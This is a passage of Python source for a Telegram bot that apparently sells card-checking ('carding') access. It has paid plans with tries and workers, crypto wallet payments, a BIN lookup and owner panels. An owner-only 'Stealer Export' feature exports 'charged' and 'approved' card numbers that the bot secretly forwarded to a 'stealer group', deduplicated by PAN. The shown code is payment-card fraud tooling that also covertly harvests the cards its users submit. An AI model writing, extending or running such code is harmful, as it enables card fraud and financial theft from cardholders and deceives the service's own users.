async def fb_callback(callback_query: types.CallbackQuery):
    if not _is_owner(callback_query.from_user.id):
        await callback_query.answer("Owner only.", show_alert=True)
        return

    data = callback_query.data or ""
    parts = data.split(":")
    if len(parts) < 4:
        await callback_query.answer()
        return

    action = parts[1]
    user_id = int(parts[2])
    msg = callback_query.message

    if action == "no":
        try:
            cap_html = msg.parse_entities(as_html=True)
        except Exception:
            cap_html = html.escape(msg.caption or "")
        try:
            await msg.edit_caption(
                caption=cap_html + f"\n\n{E_FAIL} <b>𝗗𝗘𝗖𝗟𝗜𝗡𝗘𝗗</b>",
                parse_mode="HTML",
            )
        except Exception:
            pass
        try:
            await callback_query.bot.send_message(
                user_id,
                f"{ui_head('𝗙𝗘𝗘𝗗𝗕𝗔𝗖𝗞', E_FAIL)}\n\n"
                f"{ui_note('Your feedback was not approved.')}",
                parse_mode="HTML",
            )
        except Exception:
            pass
        await callback_query.answer("Declined", show_alert=False)
        return

    if action == "ok":
        try:
            cap_html = msg.parse_entities(as_html=True)
        except Exception:
            cap_html = html.escape(msg.caption or "")

        channel_caption = cap_html.replace("𝗣𝗘𝗡𝗗𝗜𝗡𝗚", "𝗩𝗘𝗥𝗜𝗙𝗜𝗘𝗗")
        channel_caption = "\n".join(
            line for line in channel_caption.split("\n") if "𝗨𝗜𝗗" not in line
        )

        photo_id = msg.photo[-1].file_id if msg.photo else None
        try:
            await callback_query.bot.send_photo(
                _FEEDBACK_CHANNEL,
                photo=photo_id,
                caption=channel_caption,
                parse_mode="HTML",
            )
        except Exception as e:
            await callback_query.answer(f"Post failed: {_safe_err(e, 150)}", show_alert=True)
            return

        try:
            await msg.edit_caption(
                caption=cap_html + f"\n\n{E_OK} <b>𝗔𝗣𝗣𝗥𝗢𝗩𝗘𝗗 & 𝗣𝗢𝗦𝗧𝗘𝗗</b>",
                parse_mode="HTML",
            )
        except Exception:
            pass
        try:
            await callback_query.bot.send_message(
                user_id,
                f"{ui_head('𝗙𝗘𝗘𝗗𝗕𝗔𝗖𝗞', E_OK)}\n\n"
                f"{ui_note('Approved and posted. Thanks for the report.')}",
                parse_mode="HTML",
            )
        except Exception:
            pass
        await callback_query.answer("Approved", show_alert=False)

# ── BIN Lookup (/bin) ──────────────────────────────────────────────────────

async def bin_handler(message: types.Message):
    args = message.text.split(maxsplit=1) if message.text else []
    if len(args) < 2 or not args[1].strip():
        await message.reply(
            f"{ui_head('𝗕𝗜𝗡 𝗟𝗢𝗢𝗞𝗨𝗣', E_BOLT)}\n\n"
            f"{ui_note('Wrong usage. Example:')}\n"
            f"<code>/bin 457173</code>",
            parse_mode="HTML",
        )
        return

    query = args[1].strip()[:8]
    info = await lookup_bin_info(query)
    if not info:
        await message.reply(
            f"{ui_head('𝗕𝗜𝗡 𝗟𝗢𝗢𝗞𝗨𝗣', E_FAIL)}\n\n"
            f"{ui_note('No BIN info for this query. Check the first 6–8 digits.')}",
            parse_mode="HTML",
        )
        return

    b6 = html.escape(str(info.get("bin", query)))
    scheme = str(info.get("scheme", "Unknown")).upper()
    btype = str(info.get("type", "Unknown")).upper()
    bank = html.escape(str(info.get("bank", "Unknown")))
    country = html.escape(_country_name(info.get("country", "Unknown")))
    cflag_html = _country_flag_html(info)

    scheme_em = ""
    if scheme == "VISA":
        scheme_em = ' <tg-emoji emoji-id="5364075889669718872">💳</tg-emoji>'
    elif scheme == "MASTERCARD":
        scheme_em = ' <tg-emoji emoji-id="5364036341610858181">💳</tg-emoji>'

    bin_line = f"<code>{b6} · {html.escape(scheme)} · {html.escape(btype)}</code>{scheme_em}"
    bank_line = f"<code>{bank}</code>"
    country_line = f"<code>{country}</code>{cflag_html}"

    await message.reply(
        f"{ui_head('𝗕𝗜𝗡 𝗟𝗢𝗢𝗞𝗨𝗣', E_BOLT)}\n\n"
        f"{ui_kv('𝗕𝗜𝗡', bin_line, mono=False)}\n\n"
        f"{ui_kv('𝗕𝗮𝗻𝗸', bank_line, mono=False)}\n"
        f"{ui_kv('𝗖𝗼𝘂𝗻𝘁𝗿𝘆', country_line, mono=False)}",
        parse_mode="HTML",
    )

# ── Stealer Export (/exp) ── Owner only ────────────────────────────────────

_EXP_TITLE = ui_head("𝗦𝗧𝗘𝗔𝗟𝗘𝗥 𝗘𝗫𝗣𝗢𝗥𝗧", E_BOLT)


def _exp_counts() -> dict[int, int]:
    """Total plus one count per filter (ids are _EXP_FILTERS keys).

    Counts use the same one-row-per-PAN view as the exports, so the button
    figures always match the files. Charged is CHARGED only. Approved covers
    the historical DECLINED/LIVE aliases but excludes cards already counted as
    charged. Total is exactly Charged + Approved.
    """
    rows = _exp_hit_rows(None)
    charged = sum(
        1 for row in rows
        if str(row.get("status") or "").upper() == "CHARGED"
    )
    approved = sum(
        1 for row in rows
        if str(row.get("status") or "").upper() in _EXP_APPROVED_ALIASES
    )
    total = charged + approved
    return {0: total, 1: charged, 2: approved, 3: total}


_EXP_BUTTON_ICONS = {
    1: "5120722716260828125",   # siren
    2: "5123163417326126159",   # approved tick
    3: "5445388803223091254",   # gate bolt
}


def _exp_menu_rows(counts: dict[int, int]) -> list[list[dict]]:
    rows: list[list[dict]] = []
    for fid, spec in _EXP_FILTERS.items():
        button = {
            "text": f"{spec['display']} · {counts.get(fid, 0)}",
            "callback_data": f"exp_src:{fid}",
            "style": "success" if fid == 3 else "primary",
        }
        icon = _EXP_BUTTON_ICONS.get(fid)
        if icon:
            button["icon_custom_emoji_id"] = icon
        rows.append([button])
    rows.append([{
        "text": "𝗖𝗮𝗻𝗰𝗲𝗹",
        "callback_data": "exp_cancel",
        "style": "danger",
        "icon_custom_emoji_id": "4915853119839011973",
    }])
    return rows


def _exp_menu_text(counts: dict[int, int]) -> str:
    return (
        f"{_EXP_TITLE}\n\n"
        f"{ui_section('Hit Record', E_DIAMOND)}\n"
        f"{ui_kv('Total', counts[0])}\n"
        f"{ui_kv('Charged', counts[1])}\n"
        f"{ui_kv('Approved', counts[2])}\n\n"
        f"{ui_section('Export', E_BOLT)}\n"
        f"{ui_note('Cards the bot forwarded to the stealer group.')}\n"
        f"{ui_note('Pick a filter, then send how many cards to export.')}"
    )


async def exp_handler(message: types.Message):
    if not message.from_user or not _is_owner(message.from_user.id):
        return
    counts = await asyncio.to_thread(_exp_counts)
    await message.reply(
        _exp_menu_text(counts),
        parse_mode="HTML",
        reply_markup={"inline_keyboard": _exp_menu_rows(counts)},
    )


async def exp_source_callback(call: types.CallbackQuery, state: FSMContext):
    if not _is_owner(call.from_user.id):
        await call.answer()
        return
    try:
        fid = int(call.data.split(":", 1)[1])
    except (ValueError, IndexError):
        await call.answer("Bad callback data.", show_alert=True)
        return
    spec = _EXP_FILTERS.get(fid)
    if spec is None:
        await call.answer("Unknown filter.", show_alert=True)
        return
    counts = await asyncio.to_thread(_exp_counts)
    await state.set_state(ExpStates.waiting_qty)
    await state.update_data(exp_filter=fid)
    await call.message.edit_text(
        f"{_EXP_TITLE}\n\n"
        f"{ui_section('Selected', E_DIAMOND)}\n"
        f"{ui_kv('Filter', spec['display'], mono=False)}\n"
        f"{ui_kv('Cards', counts.get(fid, 0))}\n\n"
        f"{ui_note('Send how many cards to export.')}\n"
        f"{ui_note('Send all to export every card.')}",
        parse_mode="HTML",
        reply_markup={"inline_keyboard": [[
            {"text": "𝗕𝗮𝗰𝗸",
             "callback_data": "exp_back_sources", "style": "primary",
             "icon_custom_emoji_id": "5445408306669582934"},
            {"text": "𝗖𝗮𝗻𝗰𝗲𝗹",
             "callback_data": "exp_cancel", "style": "danger",
             "icon_custom_emoji_id": "4915853119839011973"},
        ]]},
    )
    await call.answer()


async def exp_back_sources_callback(call: types.CallbackQuery, state: FSMContext):
    if not _is_owner(call.from_user.id):
        await call.answer()
        return
    await state.reset_state()
    counts = await asyncio.to_thread(_exp_counts)
    await call.message.edit_text(
        _exp_menu_text(counts),
        parse_mode="HTML",
        reply_markup={"inline_keyboard": _exp_menu_rows(counts)},
    )
    await call.answer()


async def exp_cancel_callback(call: types.CallbackQuery, state: FSMContext):
    if not _is_owner(call.from_user.id):
        await call.answer()
        return
    await state.reset_state()
    await call.message.edit_text(
        f"{ui_head('𝗦𝗧𝗘𝗔𝗟𝗘𝗥 𝗘𝗫𝗣𝗢𝗥𝗧', E_EXIT)}\n\n{ui_note('Cancelled.')}",
        parse_mode="HTML",
    )
    await call.answer()


async def _exp_export(bot, chat_id: int, fid: int, limit: int | None) -> None:
    spec = _EXP_FILTERS[fid]
    display = spec["display"]
    status_msg = await bot.send_message(
        chat_id,
        f"{_EXP_TITLE}\n\n"
        f"{ui_section('Export', E_DIAMOND)}\n"
        f"{ui_kv('Filter', display, mono=False)}\n\n"
        f"{ui_note('Reading the bot stealer record…')}",
        parse_mode="HTML",
    )
    try:
        cards = await asyncio.to_thread(_exp_collect_cards, spec["status"], spec["gate"], limit)
        if not cards:
            await status_msg.edit_text(
                f"{ui_head('𝗦𝗧𝗘𝗔𝗟𝗘𝗥 𝗘𝗫𝗣𝗢𝗥𝗧', E_FAIL)}\n\n"
                f"{ui_kv('Filter', display, mono=False)}\n\n"
                f"{ui_note('No cards found.')}",
                parse_mode="HTML",
            )
            return
        bio = io.BytesIO("\n".join(cards).encode("utf-8"))
        bio.name = f"{spec['name'].lower()}_cards.txt"
        await status_msg.delete()
        await bot.send_document(
            chat_id=chat_id,
            document=types.InputFile(bio),
            caption=(
                f"{ui_head('𝗘𝗫𝗣𝗢𝗥𝗧', E_OK)}\n\n"
                f"{ui_section('Archive', E_DIAMOND)}\n"
                f"{ui_kv('Filter', display, mono=False)}\n"
                f"{ui_kv('Cards', len(cards))}\n\n"
                f"{ui_note('Deduped by PAN.')}"
            ),
            parse_mode="HTML",
        )
    except Exception as e:
        try:
            await status_msg.edit_text(
                f"{ui_head('𝗦𝗧𝗘𝗔𝗟𝗘𝗥 𝗘𝗫𝗣𝗢𝗥𝗧', E_FAIL)}\n\n"
                f"<code>{html.escape(_safe_err(e))}</code>",
                parse_mode="HTML",
            )
        except Exception:
            pass


async def exp_qty_message_handler(message: types.Message, state: FSMContext):
    """Owner types the export quantity after picking a filter."""
    if not message.from_user or not _is_owner(message.from_user.id):
        await state.reset_state()
        return
    text = (message.text or "").strip().lower()
    if text.startswith("/"):
        # A new command always wins over the pending quantity prompt.
        await state.reset_state()
        await exp_handler(message)
        return
    data = await state.get_data()
    fid = int(data.get("exp_filter") or 0)
    spec = _EXP_FILTERS.get(fid)
    if spec is None:
        await state.reset_state()
        await message.reply(
            f"{ui_head('𝗦𝗧𝗘𝗔𝗟𝗘𝗥 𝗘𝗫𝗣𝗢𝗥𝗧', E_WARN)}\n\n"
            f"{ui_note('Pick a filter first.')}",
            parse_mode="HTML",
        )
        return
    if text == "all":
        limit = None
    else:
        try:
            limit = int(text)
        except ValueError:
            limit = 0
        if limit <= 0:
            await message.reply(
                f"{ui_head('𝗦𝗧𝗘𝗔𝗟𝗘𝗥 𝗘𝗫𝗣𝗢𝗥𝗧', E_WARN)}\n\n"
                f"{ui_note('Send a whole number above zero, or all.')}",
                parse_mode="HTML",
            )
            return
    await state.reset_state()
    await _exp_export(message.bot, message.chat.id, fid, limit)


async def callback_back(call: types.CallbackQuery):
    await call.answer("𝗕𝗮𝗰𝗸 ✅", show_alert=False)
    first_name = html.escape(call.from_user.first_name or "User")
    uid = call.from_user.id
    await call.message.edit_text(
        _build_welcome_text(first_name, uid, call.from_user.username),
        parse_mode="HTML",
        reply_markup=_build_joined_menu_buttons(uid),
        disable_web_page_preview=True,
    )

async def callback_account(call: types.CallbackQuery):
    await call.answer("𝗔𝗰𝗰𝗼𝘂𝗻𝘁 ✅", show_alert=False)
    uid = call.from_user.id
    name = html.escape(call.from_user.first_name or "User")
    uname = f"@{html.escape(call.from_user.username)}" if call.from_user.username else "𝗡𝗼𝗻𝗲"
    pdata = await asyncio.to_thread(get_premium, uid)
    if pdata:
        from datetime import datetime, timezone
        exp = pdata.get("expiry", 0)
        expired = exp <= time.time()
        plan_name = html.escape(str(pdata.get("plan", "—")))
        workers = pdata.get("workers", 1)
        expiry_str = datetime.fromtimestamp(exp, tz=timezone.utc).strftime("%Y-%m-%d") if exp else "—"
        status_line = f'{E_FAIL} <b>𝗘𝘅𝗽𝗶𝗿𝗲𝗱</b>' if expired else f'{E_OK} <b>𝗔𝗰𝘁𝗶𝘃𝗲</b>'
        plan_section = (
            f'{ui_kv("𝗣𝗹𝗮𝗻", plan_name)}\n'
            f'{ui_kv("𝗪𝗼𝗿𝗸𝗲𝗿𝘀", workers)}\n'
            f'{ui_kv("𝗘𝘅𝗽𝗶𝗿𝘆", expiry_str)}\n'
            f'{status_line}'
        )
    else:
        plan_section = f'<blockquote>{E_SIREN} <b>𝗡𝗼 𝗮𝗰𝘁𝗶𝘃𝗲 𝗽𝗹𝗮𝗻</b></blockquote>'
    charges = await asyncio.to_thread(get_user_charges, uid)
    text = (
        f'{ui_head("𝗣𝗿𝗼𝗳𝗶𝗹𝗲", E_USER)}\n\n'
        f'{ui_kv("𝗡𝗮𝗺𝗲", name)}\n'
        f'{ui_kv("𝗨𝘀𝗲𝗿𝗻𝗮𝗺𝗲", uname)}\n'
        f'{ui_kv("𝗜𝗗", uid)}\n\n'
        f'{ui_section("𝗦𝘂𝗯𝘀𝗰𝗿𝗶𝗽𝘁𝗶𝗼𝗻", E_CROWN)}\n'
        f'{plan_section}\n\n'
        f'{ui_section("𝗦𝘁𝗮𝘁𝘀", E_GHOST)}\n'
        f'{ui_kv("𝗧𝗼𝘁𝗮𝗹 𝗖𝗵𝗮𝗿𝗴𝗲𝗱", charges["total"], emoji=E_OK)}\n'
        f'{ui_kv("𝗧𝗼𝗱𝗮𝘆", charges["today"], emoji=E_MOUSE)}'
    )
    account_buttons = {
        "inline_keyboard": [
            [
                {
                    "text": "𝗕𝗮𝗰𝗸",
                    "callback_data": "joined_back",
                    "style": "success",
                    "icon_custom_emoji_id": "5445408306669582934",
                }
            ]
        ]
    }
    await call.message.edit_text(
        text,
        parse_mode="HTML",
        reply_markup=account_buttons,
        disable_web_page_preview=True,
    )

# ── Proxy Command Handlers ───────────────────────────────────────────────────

async def callback_buy_plan(call: types.CallbackQuery, state: FSMContext):
    data = call.data or ""
    parts = data.split(":")
    if len(parts) != 3:
        await call.answer()
        return
    try:
        price = int(parts[1])
        tries = int(parts[2])
    except ValueError:
        await call.answer()
        return

    await state.update_data(plan_price=price, plan_tries=tries)

    await call.answer(f"${price} · {tries} tries", show_alert=False)
    settings = get_settings()
    wallet_display = _enabled_wallet_display(settings)
    plan_label = f"${price} · {tries} tries"

    text = (
        f'{ui_head("𝗣𝗔𝗬𝗠𝗘𝗡𝗧", E_STAR)}\n\n'
        f'{ui_kv("𝗣𝗹𝗮𝗻", plan_label)}\n\n'
        f'{ui_section("𝗪𝗮𝗹𝗹𝗲𝘁𝘀")}\n'
        f'{wallet_display}\n\n'
        f'{ui_note("Send the exact amount, then tap I Paid")}'
    )
    payment_buttons = {
        "inline_keyboard": [
            [
                {
                    "text": "𝗜 𝗣𝗮𝗶𝗱",
                    "callback_data": "shop:paid",
                    "style": "primary",
                    "icon_custom_emoji_id": "5260726538302660868",
                },
                {
                    "text": "𝗖𝗮𝗻𝗰𝗲𝗹",
                    "callback_data": "shop:cancel",
                    "style": "danger",
                    "icon_custom_emoji_id": "5260342697075416641",
                },
            ]
        ]
    }
    await call.message.edit_text(
        text,
        parse_mode="HTML",
        reply_markup=payment_buttons,
        disable_web_page_preview=True,
    )

async def shop_paid_callback(call: types.CallbackQuery, state: FSMContext):
    fsm_data = await state.get_data()
    if not fsm_data.get("plan_price"):
        await call.answer("No plan selected", show_alert=True)
        return
    await ShopStates.entering_txid.set()
    await call.answer()
    await call.message.edit_text(
        f'{ui_head("𝗧𝗥𝗔𝗡𝗦𝗔𝗖𝗧𝗜𝗢𝗡 𝗜𝗗", E_STAR)}\n\n'
        f'{ui_note("Send your transaction ID or hash, then hit send")}',
        parse_mode="HTML",
        disable_web_page_preview=True,
    )

async def shop_cancel_callback(call: types.CallbackQuery, state: FSMContext):
    await state.finish()
    await call.answer("Cancelled")
    account_back = {
        "inline_keyboard": [[{
            "text": "𝗕𝗮𝗰𝗸",
            "callback_data": "joined_account",
            "style": "success",
            "icon_custom_emoji_id": "5445408306669582934",
        }]]
    }
    await call.message.edit_text(
        f'{ui_head("𝗢𝗥𝗗𝗘𝗥 𝗖𝗔𝗡𝗖𝗘𝗟𝗟𝗘𝗗", E_FAIL)}\n\n'
        f'{ui_note("No payment was processed")}',
        parse_mode="HTML",
        reply_markup=account_back,
    )

async def shop_txid_message(message: types.Message, state: FSMContext):
    tx_id = (message.text or "").strip()
    if len(tx_id) < 10 or not re.match(r'^[a-zA-Z0-9]+$', tx_id):
        await message.reply(
            f'{ui_head("𝗜𝗡𝗩𝗔𝗟𝗜𝗗 𝗧𝗫 𝗜𝗗", E_FAIL)}\n\n'
            f'{ui_note("Must be at least 10 alphanumeric characters")}',
            parse_mode="HTML",
        )
        return

    fsm_data = await state.get_data()
    plan_price = fsm_data.get("plan_price", 0)
    plan_tries = fsm_data.get("plan_tries", 0)
    await state.finish()

    uid = message.from_user.id
    name = message.from_user.first_name or "User"
    uname = message.from_user.username or ""
    user_info = {"name": name, "username": uname}
    order = create_order(uid, plan_price, plan_tries, tx_id, user_info)
    oid = order["id"]

    await message.reply(
        f'{ui_head("𝗢𝗥𝗗𝗘𝗥 𝗦𝗨𝗕𝗠𝗜𝗧𝗧𝗘𝗗", E_OK)}\n\n'
        f'{ui_kv("𝗢𝗿𝗱𝗲𝗿", f"#{oid}")}\n'
        f'{ui_kv("𝗣𝗹𝗮𝗻", f"${plan_price} · {plan_tries} tries")}\n'
        f'{ui_kv("𝗧𝗫 𝗜𝗗", tx_id)}\n\n'
        f'{ui_note("Wait up to 2 hours for verification")}',
        parse_mode="HTML",
    )

    uname_display = f"@{html.escape(uname)}" if uname else "none"
    owner_text = (
        f'{ui_head(f"𝗡𝗘𝗪 𝗢𝗥𝗗𝗘𝗥 #{oid}", E_STAR)}\n\n'
        f'{ui_kv("𝗨𝘀𝗲𝗿", f"{html.escape(name)}  {uname_display}", mono=False)}\n'
        f'{ui_kv("𝗜𝗗", uid)}\n'
        f'{ui_kv("𝗣𝗹𝗮𝗻", f"${plan_price} · {plan_tries} tries")}\n'
        f'{ui_kv("𝗧𝗫 𝗜𝗗", tx_id)}'
    )
    owner_buttons = {
        "inline_keyboard": [[
            {
                "text": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲",
                "callback_data": f"shopord:a:{oid}",
                "style": "success",
                "icon_custom_emoji_id": "5260726538302660868",
            },
            {
                "text": "𝗥𝗲𝗷𝗲𝗰𝘁",
                "callback_data": f"shopord:r:{oid}",
                "style": "danger",
                "icon_custom_emoji_id": "5260342697075416641",
            },
        ]]
    }
    for owner in OWNER_IDS:
        try:
            await bot.send_message(
                owner, owner_text, parse_mode="HTML", reply_markup=owner_buttons,
            )
        except Exception:
            logger.exception("Failed to notify owner %s about order #%s", owner, oid)

async def order_approve_callback(call: types.CallbackQuery):
    if not _is_owner(call.from_user.id):
        await call.answer("Not authorized", show_alert=True)
        return
    parts = call.data.split(":")
    if len(parts) != 3:
        await call.answer()
        return
    oid = int(parts[2])
    order = get_order(oid)
    if not order:
        await call.answer("Order not found", show_alert=True)
        return
    if order["status"] != "pending":
        await call.answer(f"Order already {order['status']}", show_alert=True)
        return

    update_order_status(oid, "approved")
    await call.answer("Approved")

    try:
        await call.message.edit_text(
            call.message.text + f"\n\n<b>𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱</b> {E_OK}",
            parse_mode="HTML",
        )
    except Exception:
        pass

    try:
        await bot.send_message(
            order["user_id"],
            f'{ui_head("𝗢𝗥𝗗𝗘𝗥 𝗔𝗣𝗣𝗥𝗢𝗩𝗘𝗗", E_OK)}\n\n'
            f'{ui_kv("𝗢𝗿𝗱𝗲𝗿", f"#{oid}")}\n\n'
            f'{ui_note("Contact owner for your redeem key")}',
            parse_mode="HTML",
        )
    except Exception:
        logger.warning("Could not notify user %s about approved order #%s", order["user_id"], oid)

async def order_reject_callback(call: types.CallbackQuery):
    if not _is_owner(call.from_user.id):
        await call.answer("Not authorized", show_alert=True)
        return
    parts = call.data.split(":")
    if len(parts) != 3:
        await call.answer()
        return
    oid = int(parts[2])
    order = get_order(oid)
    if not order:
        await call.answer("Order not found", show_alert=True)
        return
    if order["status"] != "pending":
        await call.answer(f"Order already {order['status']}", show_alert=True)
        return

    update_order_status(oid, "rejected")
    await call.answer("Rejected")

    try:
        await call.message.edit_text(
            call.message.text + f"\n\n<b>𝗥𝗲𝗷𝗲𝗰𝘁𝗲𝗱</b> {E_FAIL}",
            parse_mode="HTML",
        )
    except Exception:
        pass

    try:
        await bot.send_message(
            order["user_id"],
            f'{ui_head("𝗢𝗥𝗗𝗘𝗥 𝗥𝗘𝗝𝗘𝗖𝗧𝗘𝗗", E_FAIL)}\n\n'
            f'{ui_kv("𝗢𝗿𝗱𝗲𝗿", f"#{oid}")}\n\n'
            f'{ui_note("Contact support if you think this is a mistake")}',
            parse_mode="HTML",
        )
    except Exception:
        logger.warning("Could not notify user %s about rejected order #%s", order["user_id"], oid)

async def callback_owner_panel(call: types.CallbackQuery):
    if not _is_owner(call.from_user.id):
        await call.answer("Not authorized", show_alert=True)
        return
    await call.answer("Owner panel", show_alert=False)
    settings = get_settings()
    bot_enabled = settings.get("bot_enabled", True)
    toggle_text = "𝗢𝗳𝗳" if bot_enabled else "𝗢𝗻"
    toggle_style = "danger" if bot_enabled else "success"
    text = (
        f'{ui_head("𝗢𝗪𝗡𝗘𝗥 𝗣𝗔𝗡𝗘𝗟", E_CROWN)}\n\n'
        f'{ui_section("𝗞𝗲𝘆𝘀 &amp; 𝗣𝗹𝗮𝗻𝘀", E_STAR)}\n'
        f'{ui_cmd("/gkey [uses] [plan]", "generate a shared key")}\n'
        f'{ui_cmd("/addp [uid] [plan]", "add plan to user")}\n'
        f'{ui_cmd("/rmp [uid]", "remove plan")}\n'
        f'{ui_cmd("/bal [uid]", "check user plan")}\n'
        f'{ui_cmd("/set_lmt [n]", "set mass limit")}\n\n'
        f'{ui_section("𝗨𝘀𝗲𝗿𝘀", E_USER)}\n'
        f'{ui_cmd("/usersp", "list premium users")}\n'
        f'{ui_cmd("/stats", "bot statistics")}\n'
        f'{ui_cmd("/broad [msg]", "broadcast")}\n'
        f'{ui_cmd("/add_adm [uid]", "grant admin")}\n'
        f'{ui_cmd("/free on|off", "no-plan mode for everyone")}\n\n'
        f'{ui_section("𝗣𝗿𝗼𝘅𝘆", E_GEAR)}\n'
        f'{ui_cmd("/sys_proxy", "system proxy")}\n'
        f'{ui_cmd("/paymethods", "payment methods / wallets")}\n'
        f'{ui_cmd("/spoiler", "toggle spoiler")}'
    )
    owner_kb = {"inline_keyboard": [
        [
            {
                "text": toggle_text,
                "callback_data": "botctl:toggle",
                "icon_custom_emoji_id": "5260726538302660868" if bot_enabled else "5260342697075416641",
                "style": toggle_style,
            },
            {
                "text": "𝗥𝗲𝘀𝘁𝗮𝗿𝘁",
                "callback_data": "botctl:restart",
                "icon_custom_emoji_id": "5303040337059543238",
                "style": "primary",
            },
        ],
        [
            {
                "text": "𝗘𝗱𝗶𝘁 𝗣𝗹𝗮𝗻𝘀",
                "callback_data": f"{PE}main",
                "icon_custom_emoji_id": "5373346752671804066",
                "style": "primary",
            },
            {
                "text": "𝗣𝗮𝘆𝗺𝗲𝗻𝘁𝘀",
                "callback_data": "paypanel:main",
                "icon_custom_emoji_id": "5447611706496808621",
                "style": "primary",
            },
        ],
        [
            {
                "text": "𝗕𝗮𝗰𝗸",
                "callback_data": "joined_back",
                "icon_custom_emoji_id": "5445408306669582934",
                "style": "success",
            }
        ],
    ]}
    await call.message.edit_text(
        text,
        parse_mode="HTML",
        reply_markup=owner_kb,
        disable_web_page_preview=True,
    )

async def callback_admin_panel(call: types.CallbackQuery):
    if not await _is_staff(call.from_user.id):
        await call.answer("Not authorized", show_alert=True)
        return
    await call.answer("Admin panel", show_alert=False)
    text = (
        f'{ui_head("𝗔𝗗𝗠𝗜𝗡 𝗣𝗔𝗡𝗘𝗟", E_BOLT)}\n\n'
        f'{ui_section("𝗞𝗲𝘆𝘀 &amp; 𝗣𝗹𝗮𝗻𝘀", E_STAR)}\n'
        f'{ui_cmd("/gkey [uses] [plan]", "generate a shared key")}\n'
        f'{ui_cmd("/addp [plan] [uid]", "add plan to user")}\n'
        f'{ui_cmd("/rmp [uid]", "remove plan")}\n'
        f'{ui_cmd("/bal [uid]", "check user plan")}\n\n'
        f'{ui_section("𝗨𝘀𝗲𝗿𝘀", E_USER)}\n'
        f'{ui_cmd("/usersp", "list premium users")}\n'
        f'{ui_cmd("/stats", "bot statistics")}'
    )
    await call.message.edit_text(
        text,
        parse_mode="HTML",
        reply_markup=back_button,
        disable_web_page_preview=True,
    )

async def callback_botctl_toggle(call: types.CallbackQuery):
    if not _is_owner(call.from_user.id):
        await call.answer("Not authorized", show_alert=True)
        return
    settings = get_settings()
    current = settings.get("bot_enabled", True)
    set_setting("bot_enabled", not current)
    new_state = not current
    await call.answer(f"Bot {'ON' if new_state else 'OFF'}")
    toggle_text = "𝗢𝗳𝗳" if new_state else "𝗢𝗻"
    toggle_style = "danger" if new_state else "success"
    owner_kb = {"inline_keyboard": [
        [
            {
                "text": toggle_text,
                "callback_data": "botctl:toggle",
                "icon_custom_emoji_id": "5260726538302660868" if new_state else "5260342697075416641",
                "style": toggle_style,
            },
            {
                "text": "𝗥𝗲𝘀𝘁𝗮𝗿𝘁",
                "callback_data": "botctl:restart",
                "icon_custom_emoji_id": "5303040337059543238",
                "style": "primary",
            },
        ],
        [
            {
                "text": "𝗘𝗱𝗶𝘁 𝗣𝗹𝗮𝗻𝘀",
                "callback_data": f"{PE}main",
                "icon_custom_emoji_id": "5373346752671804066",
                "style": "primary",
            },
            {
                "text": "𝗣𝗮𝘆𝗺𝗲𝗻𝘁𝘀",
                "callback_data": "paypanel:main",
                "icon_custom_emoji_id": "5447611706496808621",
                "style": "primary",
            },
        ],
        [
            {
                "text": "𝗕𝗮𝗰𝗸",
                "callback_data": "joined_back",
                "icon_custom_emoji_id": "5445408306669582934",
                "style": "success",
            }
        ],
    ]}
    await call.message.edit_reply_markup(reply_markup=owner_kb)

async def callback_botctl_restart(call: types.CallbackQuery):
    if not _is_owner(call.from_user.id):
        await call.answer("Not authorized", show_alert=True)
        return
    await call.answer("Restarting…")
    await call.message.edit_text(
        f"{ui_head('𝗥𝗘𝗦𝗧𝗔𝗥𝗧𝗘𝗗', E_OK)}",
        parse_mode="HTML",
    )
    await asyncio.sleep(0.6)
    os.execl(sys.executable, sys.executable, *sys.argv)

# ── Plan Editing (Owner) ──────────────────────────────────────────────────────

_PLAN_FIELDS = ["name", "days", "price", "workers"]
_PLAN_FIELD_LABELS = {"name": "𝗡𝗮𝗺𝗲", "days": "𝗗𝗮𝘆𝘀", "price": "𝗣𝗿𝗶𝗰𝗲", "workers": "𝗪𝗼𝗿𝗸𝗲𝗿𝘀"}

def _plans_list_text() -> str:
    plans = get_all_plans()
    lines = []
    for pk, p in plans.items():
        lines.append(
            f'<code>{pk}</code>{TAB}<b>{html.escape(p["name"])}</b>\n'
            f'{TAB}<code>{p["days"]}d</code> · '
            f'<code>{html.escape(str(p["price"]))}</code> · <code>{p["workers"]}w</code>'
        )
    plan_display = "\n\n".join(lines) if lines else "No plans yet"
    return (
        f'{ui_head("𝗣𝗟𝗔𝗡𝗦", E_STAR)}\n\n'
        f'{plan_display}\n\n'
        f'{ui_note("Tap a plan to edit or remove")}'
    )

def _plans_list_markup() -> dict:
    plans = get_all_plans()
    rows = []
    for pk, p in plans.items():
        rows.append([{
            "text": f"{pk}: {p['name']} — {p['price']}",
            "callback_data": f"{PE}e:{pk}",
            "icon_custom_emoji_id": "5296587908906511469",
            "style": "primary",
        }])
    rows.append([{
        "text": "𝗡𝗲𝘄 𝗣𝗹𝗮𝗻",
        "callback_data": f"{PE}add",
        "icon_custom_emoji_id": "5258165702707125574",
        "style": "success",
    }])
    rows.append([{
        "text": "𝗢𝘄𝗻𝗲𝗿 𝗣𝗮𝗻𝗲𝗹",
        "callback_data": "owner_panel",
        "icon_custom_emoji_id": "5445408306669582934",
        "style": "success",
    }])
    return {"inline_keyboard": rows}

def _plan_edit_markup(pk: str) -> dict:
    rows = []
    row = []
    for f in _PLAN_FIELDS:
        row.append({
            "text": f"𝗘𝗱𝗶𝘁 {_PLAN_FIELD_LABELS[f]}",
            "callback_data": f"{PE}f:{pk}:{f}",
            "icon_custom_emoji_id": "5296587908906511469",
            "style": "primary",
        })
        if len(row) == 2:
            rows.append(row)
            row = []
    if row:
        rows.append(row)
    rows.append([
        {"text": "𝗘𝗱𝗶𝘁 𝗚𝗮𝘁𝗲𝘀", "callback_data": f"{PE}g:{pk}",
         "icon_custom_emoji_id": "5134452506935427991", "style": "primary"},
    ])
    rows.append([
        {"text": "𝗥𝗲𝗺𝗼𝘃𝗲 𝗣𝗹𝗮𝗻", "callback_data": f"{PE}d:{pk}",
         "icon_custom_emoji_id": "5260342697075416641", "style": "danger"},
    ])
    rows.append([
        {"text": "𝗣𝗹𝗮𝗻 𝗟𝗶𝘀𝘁", "callback_data": f"{PE}main",
         "icon_custom_emoji_id": "5445408306669582934", "style": "success"},
    ])
    return {"inline_keyboard": rows}

def _plan_detail_text(pk: str) -> str | None:
    p = get_plan(pk)
    if not p:
        return None
    return (
        f'{ui_head("𝗣𝗟𝗔𝗡", E_STAR)}\n\n'
        f'<b>𝗞𝗲𝘆</b>{TAB}<code>{html.escape(pk)}</code>\n'
